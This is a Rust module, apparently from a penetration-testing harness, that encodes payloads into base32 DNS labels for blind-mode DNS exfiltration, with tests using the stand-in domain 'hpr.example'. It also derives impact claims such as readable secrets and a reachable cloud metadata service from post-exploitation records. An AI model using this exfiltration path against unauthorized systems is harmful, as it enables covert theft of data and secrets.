//! Impact derivation and bounded DNS exfiltration (HARBOR POST PART 7 §7.2, PART 10):
//! what the session *proved* — derived from the records alone, never asserted — and the
//! blind-mode egress path: a payload chunked into base32 labels under a domain the
//! operator declared, each label within the DNS 63-character limit, the label count
//! bounded by the command budget.

use serde::{Deserialize, Serialize};

use crate::error::{Error, Result};
use crate::harbor_post::channel::Caps;
use crate::harbor_post::ephemeral::Ephemeral;
use crate::harbor_post::Record;

/// The RFC 4648 base32 alphabet, lowercase on the wire (DNS is case-insensitive).
const ALPHABET: [u8; 32] = *b"abcdefghijklmnopqrstuvwxyz234567";

/// Encodes `bytes` as base32 (RFC 4648, no padding): five input bytes become eight
/// output characters, most-significant bit first. A trailing partial group emits only
/// `ceil(bits/5)` characters, so decoding recovers exactly the input length.
#[must_use]
pub fn b32_encode(bytes: &[u8]) -> String {
    let mut out = String::with_capacity(bytes.len().div_ceil(5) * 8);
    for chunk in bytes.chunks(5) {
        let nbits = chunk.len() * 8;
        let nchars = nbits.div_ceil(5);
        // A trailing partial group is left-aligned in its characters: the data occupies
        // the top `nbits` of the `nchars * 5` bit window, the low bits are zero padding.
        let shift = u32::try_from(nchars * 5 - nbits).unwrap_or_default();
        let n = chunk.iter().fold(0u64, |acc, &b| (acc << 8) | u64::from(b)) << shift;
        for i in (0..u32::try_from(nchars).unwrap_or_default()).rev() {
            let idx = ((n >> (i * 5)) & 31) as usize;
            out.push(ALPHABET[idx] as char);
        }
    }
    out
}

/// Decodes one base32 label back to bytes. Characters outside the alphabet (a domain
/// suffix, for instance) are skipped; the accumulated bits yield exactly the encoded
/// length back.
pub fn b32_decode(label: &str) -> Result<Vec<u8>> {
    let mut bits: u64 = 0;
    let mut nbits = 0u32;
    let mut out = Vec::new();
    for c in label.bytes() {
        let c = c.to_ascii_lowercase();
        let idx = if c.is_ascii_lowercase() {
            u64::from(c - b'a')
        } else if (b'2'..=b'7').contains(&c) {
            u64::from(c - b'2') + 26
        } else {
            continue;
        };
        bits = (bits << 5) | idx;
        nbits += 5;
        if nbits >= 8 {
            nbits -= 8;
            out.push(((bits >> nbits) & 0xff) as u8);
        }
    }
    Ok(out)
}

/// Chunks `payload` into DNS labels under `domain`: 30 bytes per label, base32-encoded,
/// each label prefixed by its chunk index so the reassembly order is explicit. Bounded
/// by `max_labels`; the remainder beyond the bound is dropped and recorded by the caller.
#[must_use]
pub fn dns_labels(payload: &[u8], domain: &str, max_labels: usize) -> Vec<String> {
    let chunks: Vec<&[u8]> = payload.chunks(30).collect();
    let kept = chunks.len().min(max_labels);
    chunks
        .iter()
        .take(kept)
        .enumerate()
        .map(|(i, chunk)| format!("{i:04x}.{}.{}", b32_encode(chunk), domain))
        .collect()
}

/// Reassembles the labels of [`dns_labels`] back into the payload, verifying the index
/// sequence is unbroken. A gap is a data error — the harness never reassembles a hole.
pub fn dns_reassemble(labels: &[String]) -> Result<Vec<u8>> {
    let mut seq = 0u32;
    let mut out = Vec::new();
    for label in labels {
        let (index, rest) = label.split_once('.').ok_or_else(|| Error::Data { name: "dns-label".into(), reason: format!("no index in `{label}`") })?;
        let idx = u32::from_str_radix(index, 16).map_err(|e| Error::Data { name: "dns-label".into(), reason: e.to_string() })?;
        if idx != seq {
            return Err(Error::Data { name: "dns-reassembly".into(), reason: format!("gap at chunk {seq}, got {idx}") });
        }
        seq += 1;
        // The body is the first dot-separated part; the domain suffix is skipped.
        let body = rest.split('.').next().unwrap_or(rest);
        out.extend(b32_decode(body)?);
    }
    Ok(out)
}

/// One proved impact statement: the claim and the record names that prove it.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ImpactStatement {
    /// The claim, in one sentence, evidence-bound.
    pub claim: String,
    /// The record names (`G-01:identity`, …) that prove it.
    pub evidence: Vec<String>,
}

/// Derives the impact statements from the session's records and caps alone: every claim
/// cites the records that proved it, and a claim without a record is never emitted.
#[must_use]
pub fn derive_impact(records: &[Record], caps: &Caps, ephemeral: Ephemeral) -> Vec<ImpactStatement> {
    let mut out = Vec::new();
    let proved = |stage: &str| records.iter().any(|r| r.stage == stage && r.proof.as_deref() == Some("Proved"));

    if proved("G-01") {
        let user = if caps.user.is_empty() { "an unknown user" } else { &caps.user };
        out.push(ImpactStatement { claim: format!("code ran on the host as {user}"), evidence: vec!["G-01:identity".into()] });
    }
    if records.iter().any(|r| r.stage == "G-02") {
        out.push(ImpactStatement {
            claim: format!("host is {}; its state {} persist across requests", ephemeral.as_str(), if ephemeral.persistent() { "does" } else { "does not" }),
            evidence: vec!["G-02:env".into()],
        });
    }
    if caps.file_read && records.iter().any(|r| r.stage == "G-06") {
        out.push(ImpactStatement { claim: "environment secrets are readable by the primitive".into(), evidence: vec!["G-06:secrets".into()] });
    }
    if caps.file_write {
        out.push(ImpactStatement { claim: "the host is writable by the primitive".into(), evidence: vec!["G-03:files".into()] });
    }
    if records.iter().any(|r| r.stage == "G-09" && r.detail.contains("metadata reachable")) {
        out.push(ImpactStatement { claim: "the cloud metadata service is reachable from the host".into(), evidence: vec!["G-09:pivot".into(), "G-08:runtime".into()] });
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn base32_round_trips() {
        let data = b"hello world";
        let enc = b32_encode(data);
        assert_eq!(b32_decode(&enc).unwrap(), data.to_vec());
        // Known vector: RFC 4648 "foob" → "MZXW6YQ" (7 chars, no padding).
        assert_eq!(b32_encode(b"foob"), "mzxw6yq");
    }

    #[test]
    fn dns_round_trip_64k() {
        let payload: Vec<u8> = (0..65_536u32).map(|i| (i % 251) as u8).collect();
        let labels = dns_labels(&payload, "hpr.example", usize::MAX);
        assert_eq!(labels.len(), 65_536usize.div_ceil(30));
        assert!(labels.iter().all(|l| l.split('.').next().unwrap().len() <= 63));
        let back = dns_reassemble(&labels).unwrap();
        assert_eq!(back, payload);
    }

    #[test]
    fn gap_in_labels_is_an_error() {
        let labels = dns_labels(b"abcdef", "hpr.example", usize::MAX);
        let mut gapped = labels.clone();
        gapped[0] = gapped[0].replace("0000", "0002");
        assert!(dns_reassemble(&gapped).is_err());
    }

    #[test]
    fn impact_claims_cite_records() {
        let mut caps = Caps::minimal(crate::harbor_post::dialect::Dialect::Bash);
        caps.file_read = true;
        caps.user = "app".into();
        let records = vec![
            Record { stage: "G-01".into(), name: "identity".into(), detail: String::new(), command: None, pe: "PE1".into(), sent: None, received: None, proof: Some("Proved".into()), prev: None, origin: "f".into() },
            Record { stage: "G-02".into(), name: "env".into(), detail: String::new(), command: None, pe: "PE1".into(), sent: None, received: None, proof: None, prev: Some(0), origin: "f".into() },
        ];
        let out = derive_impact(&records, &caps, Ephemeral::Container);
        assert!(out.iter().any(|s| s.claim.contains("as app")));
        assert!(out.iter().any(|s| s.claim.contains("container")));
        // No G-06 record: no secrets claim, even with file_read.
        assert!(!out.iter().any(|s| s.claim.contains("secrets")));
    }
}